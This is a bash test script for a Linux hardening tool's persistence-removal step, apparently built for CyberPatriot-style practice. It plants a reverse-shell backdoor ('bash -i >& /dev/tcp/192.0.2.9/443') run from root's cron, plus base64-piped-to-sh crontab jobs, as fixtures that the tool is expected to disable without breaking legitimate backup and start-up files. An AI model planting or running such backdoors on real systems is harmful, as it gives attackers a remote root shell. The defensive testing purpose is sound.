#!/usr/bin/env bash
# 100-persistence.sh --apply on things a business needs: stock files of xrdp, mysql-server and rkhunter, backup jobs, start-up
# files that must still parse, settings files without a last newline, the scoring engine's files, user crontabs.
# Runs as root in a container (systemctl is a stub).
if (( EUID != 0 )); then echo "persist-required: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
ex() { [[ -e $1 ]] && echo there || echo gone; }
B=/usr/local/lib/qa/beacon; mkdir -p /usr/local/lib/qa; printf '#!/bin/sh\nexit 0\n' >$B; chmod 755 $B
# stock files that read a file no package lists (/etc/profile, /etc/mysql/debian.cnf, /etc/default/*)
mkdir -p /etc/xrdp /etc/mysql /etc/logrotate.d
[[ -f /etc/xrdp/startwm.sh ]] || printf '#!/bin/sh\nif test -r /etc/profile; then\n\t. /etc/profile\nfi\ntest -x /etc/X11/Xsession && exec /etc/X11/Xsession\nexec /bin/sh /etc/X11/Xsession\n' >/etc/xrdp/startwm.sh
[[ -f /etc/mysql/debian.cnf ]] || printf '[client]\nuser=x\n' >/etc/mysql/debian.cnf
printf '%s\n' '/var/log/mysql.log {' '  daily' '  postrotate' '    test -x /usr/bin/true || exit 0' '    MYADMIN="/usr/bin/true --defaults-file=/etc/mysql/debian.cnf"' '    if [ -z "`$MYADMIN ping 2>/dev/null`" ]; then' '      if killall -q -s0 -umysql mysqld; then' '        exit 1' '      fi' '    else' '      $MYADMIN flush-logs' '    fi' '  endscript' '}' >/etc/logrotate.d/qa-mysql
echo 'QA_RUN=""' >/etc/default/qa-hunter; echo 'DPkg::Post-Invoke { "if [ -x /usr/bin/true ] && grep -qiE '"'^QA_RUN=.?(true|yes)' /etc/default/qa-hunter"'; then /usr/bin/true; fi"; };' >/etc/apt/apt.conf.d/90qa-hunter
# backup jobs: output files and data are not programs; one planted line does not take the job with it
mkdir -p /srv/backups /etc/qaapp /etc/cron.weekly /etc/update-motd.d; echo 'Authorized use only' >/etc/qaapp/banner; : >/srv/backups/old.tgz
printf '#!/bin/sh\ntar -czf /srv/backups/www-$(date +%%F).tgz /var/www/html\ntar -czf /srv/backups/old.tgz \\\n  /srv/site \\\n  /srv/none\n' >/etc/cron.daily/qa-site
printf '#!/bin/sh\nmysqldump --all-databases | gzip > /srv/backups/db.sql.gz\n' >/etc/cron.daily/qa-db
printf '#!/bin/sh\n. /etc/environment\n/usr/bin/find /var/www -name core -delete\ncp /etc/passwd /srv/backups/passwd.bak\n' >/etc/cron.weekly/qa-keep
printf '#!/bin/sh\n/usr/bin/tar -czf - /var/www | /usr/bin/ssh backup@b.example.invalid "cat >x.tgz"\n%s\n' $B >/etc/cron.daily/qa-copy
printf '#!/bin/sh\ncat /etc/qaapp/banner\n' >/etc/update-motd.d/99-qa-legal; chmod 755 /etc/cron.*/qa-* /etc/update-motd.d/99-qa-legal
# start-up files: an if whose only command goes, a loop that cannot lose its line
printf 'if [ "$(id -u)" -ge 1000 ]; then\n  %s &\nfi\nexport SITE=main\n' $B >/etc/profile.d/zz-qa-sync.sh
printf 'until %s; do\n  sleep 1\ndone\n' $B >/etc/profile.d/zz-qa-wait.sh
printf 'APP_PORT=8443\nAPP_NODE=$(cat /etc/qaapp/node)\nAPP_KEY=$(%s)\nAPP_DATA=/srv/qaapp' $B >/etc/default/qaapp; echo n1 >/etc/qaapp/node
# the scoring engine (made-up layout)
mkdir -p /opt/CCSClient /opt/CyberPatriot /etc/systemd/system/CCSClient.service.d /root/.config/autostart
for x in /opt/CCSClient/CCSClient /opt/CyberPatriot/notify; do printf '#!/bin/sh\n' >$x; chmod 755 $x; done
printf '[Service]\nExecStart=/opt/CCSClient/CCSClient\n' >/etc/systemd/system/CCSClient.service.d/run.conf
echo '/opt/CyberPatriot/notify &' >/etc/profile.d/zz-qa-score.sh; printf '[Desktop Entry]\nExec=/opt/CyberPatriot/notify\n' >/root/.config/autostart/qa-score.desktop
# a backdoor whose path begins another path, and jobs in user crontabs
printf '#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.9/443 0>&1\n' >/usr/local/bin/qasync; printf '#!/bin/bash\n/usr/bin/tar -cf /srv/b.tar /srv/data\n' >/usr/local/bin/qasync-backup.sh; chmod 755 /usr/local/bin/qasync*
printf '*/5 * * * * root /usr/local/bin/qasync\n30 1 * * * root /usr/local/bin/qasync-backup.sh\n' >/etc/cron.d/qa-sync
id qacron >/dev/null 2>&1 || useradd -m -s /bin/bash qacron
if command -v crontab >/dev/null; then for u in qacron root; do printf '* * * * * echo dHJ1ZQo= | base64 -d | sh\n5 5 * * * /usr/bin/true\n' | crontab -u $u -; done; fi
cp /etc/xrdp/startwm.sh /root/qa-startwm; cp /etc/logrotate.d/qa-mysql /root/qa-mysql; spool=$(stat -c %Y /var/spool/cron/crontabs 2>/dev/null); sleep 1.1
W=$(mktemp -d); cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"
printf 'FORENSICS_DONE="yes"\nTROJAN_FIX="no"\nREQUIRED_SERVICES=(xrdp cron mysql)\n' >>"$W/config.conf"
export CP_STATE_DIR="$W/state" CP_TS=qa; mkdir -p "$CP_STATE_DIR"
mkdir -p "$W/stub"; printf '#!/bin/sh\nexit 0\n' >"$W/stub/systemctl"; chmod +x "$W/stub/systemctl"; export PATH="$W/stub:$PATH"
run() { (cd "$W" && CP_ASSUME_YES=1 bash ./100-persistence.sh "$1" >"$W/$2" 2>&1 </dev/null); }
state() { find /etc /var/spool/cron /usr/local /opt -type f -exec md5sum {} + 2>/dev/null | sort; }
state >"$W/s"; run --audit audit; eq "audit changes nothing" "" "$(state | diff "$W/s" -)"
run --apply out
eq "xrdp's session script unchanged" "" "$(diff /etc/xrdp/startwm.sh /root/qa-startwm)"
eq "mysql's logrotate script unchanged" "" "$(diff /etc/logrotate.d/qa-mysql /root/qa-mysql)"
eq "an apt hook that reads a settings file stays" 1 "$(grep -c '^DPkg' /etc/apt/apt.conf.d/90qa-hunter)"
eq "backup jobs stay" "there there there" "$(ex /etc/cron.daily/qa-site) $(ex /etc/cron.daily/qa-db) $(ex /etc/cron.weekly/qa-keep)"
eq "... unchanged" 0 "$(cat /etc/cron.daily/qa-site /etc/cron.daily/qa-db /etc/cron.weekly/qa-keep | grep -c disabled)"
eq "a planted line does not take the backup job with it" "1 0" "$(grep -c '^/usr/bin/tar' /etc/cron.daily/qa-copy) $(grep -c "^$B" /etc/cron.daily/qa-copy)"
eq "a login message stays" there "$(ex /etc/update-motd.d/99-qa-legal)"
eq "an if that lost its only command still parses" "0 main" "$(sh -n /etc/profile.d/zz-qa-sync.sh; echo $?) $(dash -c '. /etc/profile.d/zz-qa-sync.sh; echo $SITE')"
eq "... and the program is off" 0 "$(grep -c "^  $B" /etc/profile.d/zz-qa-sync.sh)"
eq "a loop that would fall apart is left and reported" "0 yes" "$(grep -c disabled /etc/profile.d/zz-qa-wait.sh) $(grep -q 'REPORT.*zz-qa-wait.sh was left as it is' "$W/out" && echo yes)"
eq "/etc/default: plain values stay, also a last line without a newline" 3 "$(grep -cE '^APP_(PORT=8443|NODE=.*|DATA=/srv/qaapp)$' /etc/default/qaapp)"
eq "/etc/default: the value filled by the program is off" 0 "$(grep -c '^APP_KEY' /etc/default/qaapp)"
eq "the scoring engine's drop-in, start-up line and autostart entry stay" "there 1 there" "$(ex /etc/systemd/system/CCSClient.service.d/run.conf) $(grep -c '^/opt/Cyb' /etc/profile.d/zz-qa-score.sh) $(ex /root/.config/autostart/qa-score.desktop)"
eq "only the backdoor's cron line goes" "1 1" "$(grep -c '^# disabled.*qasync$' /etc/cron.d/qa-sync) $(grep -c '^30 1 .*qasync-backup.sh' /etc/cron.d/qa-sync)"
if command -v crontab >/dev/null; then for u in qacron root; do
  eq "$u's crontab: the encoded job is off, the other stays" "0 1" "$(crontab -u $u -l | grep -c '^\*.*base64') $(crontab -u $u -l | grep -c '^5 5')"; done
  eq "cron is told to read them again" yes "$( (( $(stat -c %Y /var/spool/cron/crontabs) > spool )) && echo yes)"; fi
# nothing else names the program any more, but the loop still waits for it: without it every login would hang there
state >"$W/s"; run --apply out2; eq "a program the loop left behind still waits for stays, and is named" "there yes" "$(ex $B) $(grep -q "$B stays: a line of /etc/profile.d/zz-qa-wait.sh still runs it" "$W/out2" && echo yes)"
eq "second run changes nothing" "" "$(state | diff "$W/s" -)"
(( fail )) && grep -hE 'CHANGED|ERROR|qa' "$W/out" | cut -c1-220 | head -60
echo "persist-required: $pass passed, $fail failed"; (( fail == 0 ))
